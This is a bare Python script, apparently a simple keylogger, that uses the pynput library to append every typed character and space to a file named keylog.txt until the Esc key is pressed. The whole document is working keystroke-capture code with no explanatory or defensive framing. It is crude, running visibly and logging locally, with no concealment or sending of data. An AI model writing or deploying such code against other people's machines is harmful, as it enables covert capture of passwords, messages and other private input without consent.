from pynput.keyboard import Key, Listener

def on_press(key):
    with open("keylog.txt", "a") as f:
        try:
            if hasattr(key, 'char') and key.char is not None:
                f.write(f"{key.char}")
            elif key == Key.space:
                f.write(" ")
        except Exception:
            pass

def on_release(key):
    if key == Key.esc:
        return False

with Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()
